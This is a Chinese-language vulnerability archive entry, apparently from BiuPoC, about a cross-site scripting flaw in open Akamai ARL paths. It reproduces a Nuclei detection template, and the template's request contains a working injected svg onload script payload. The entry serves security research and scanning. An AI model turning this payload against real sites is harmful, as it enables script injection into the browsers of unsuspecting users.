---
title: 'akamai-arl-xss: Open Akamai ARL - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: akamai arl xss
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/akamai/akamai-arl-xss.yaml
biupoc_url: https://poc.biu.life/ti/hT-Oz89IyRpOyzWXodwITY7LcaBGurDfgN-M09Yu0sx94Ned0MSc7NZmtCd-nZBEcTY6IYBXPGhVtv68pGRN7QQt5Q4W-YGi5JWu
references:
- https://hackerone.com/reports/1315898
- https://s4e.io/tools/open-akamai-arl-xss-vulnerability
- https://hackerone.com/reports/1317031
- https://vulners.com/hackerone/H1:1315898
- https://github.com/war-and-code/akamai-arl-hack
- https://hackerone.com/reports/1317024
- https://bugreader.com/assafhh@akamai-arl-xss-in-apple-268
- https://anontriager.medium.com/3500-bug-hacking-akamai-arl-621c26e706b8
- https://warandcode.com/post/akamai-arl-hack/
- https://hackerone.com/reports/1305477
---

# akamai-arl-xss: Open Akamai ARL - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hT-Oz89IyRpOyzWXodwITY7LcaBGurDfgN-M09Yu0sx94Ned0MSc7NZmtCd-nZBEcTY6IYBXPGhVtv68pGRN7QQt5Q4W-YGi5JWu) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：akamai arl xss
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Open Akamai ARL contains a cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site.

## PoC

```yaml
id: akamai-arl-xss

info:
  name: Open Akamai ARL - Cross-Site Scripting
  author: pdteam
  severity: high
  description: Open Akamai ARL contains a cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site.
  reference:
    - https://github.com/war-and-code/akamai-arl-hack
    - https://twitter.com/SpiderSec/status/1421176297548435459
    - https://warandcode.com/post/akamai-arl-hack/
    - https://github.com/cybercdh/goarl
    - https://community.akamai.com/customers/s/article/WebPerformanceV1V2ARLChangeStartingFebruary282021?language=en_US
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79,CWE-83
  metadata:
    max-request: 1
  tags: akamai,xss,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/7/0/33/1d/www.citysearch.com/search?what=x&where=place%22%3E%3Csvg+onload=confirm(document.domain)%3E"

    matchers-condition: and
    matchers:
      - type: word
        condition: and
        words:
          - '"><svg onload=confirm(document.domain)>'
          - 'Suggestions for improving the results'

      - type: word
        part: header
        words:
          - 'text/html'
# digest: 490a00463044022065a78ae82d855e24cd1b65a443be6b331f90d9a481e1e6c8ac6bffcbe06c2d4d022056b020c1d0fbb9632ccd0bee2316555a2ef71e330be863fdbd9e05f917bfe3ba:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_akamai-arl-xss-open-akamai-arl-cross-site-scripting.yaml`](../../pocs/2025/2025_akamai-arl-xss-open-akamai-arl-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/akamai/akamai-arl-xss.yaml
- https://hackerone.com/reports/1315898
- https://s4e.io/tools/open-akamai-arl-xss-vulnerability
- https://hackerone.com/reports/1317031
- https://vulners.com/hackerone/H1:1315898
- https://github.com/war-and-code/akamai-arl-hack
- https://hackerone.com/reports/1317024
- https://bugreader.com/assafhh@akamai-arl-xss-in-apple-268
- https://anontriager.medium.com/3500-bug-hacking-akamai-arl-621c26e706b8
- https://warandcode.com/post/akamai-arl-hack/
- https://hackerone.com/reports/1305477
